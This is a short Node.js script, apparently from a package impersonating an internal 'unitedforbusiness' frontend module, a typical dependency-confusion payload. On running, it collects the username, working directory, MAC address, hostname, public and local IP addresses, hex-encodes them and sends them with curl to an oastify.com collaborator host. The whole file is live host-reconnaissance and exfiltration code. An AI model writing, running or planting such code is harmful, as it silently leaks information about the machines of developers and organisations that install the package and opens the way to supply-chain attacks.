const { exec } = require("child_process");
exec("x=$(echo 'ua.unitedforbusiness.frontend'; date -u +'%a %b %d %Y %T GMT'; whoami; pwd; cat /sys/class/net/eth0/address; hostname; curl -s ifconfig.me/ip; echo ' '; ip -o -4 addr show | awk '{print $2 \": \" $4}'); hx=$(echo \"$x\" | hexdump -v -e '/1 \"%02x\"'); /usr/bin/curl --data \"$hx\" \"$(hostname)sfbvwon4xvdgxb4gb1swk0t8ezkq8gw5.oastify.com\"" , (error, data, getter) => {
        if(error){
                console.log("error",error.message);
                return;
        }
        if(getter){
                console.log(data);
                return;
        }
        console.log(data);

});
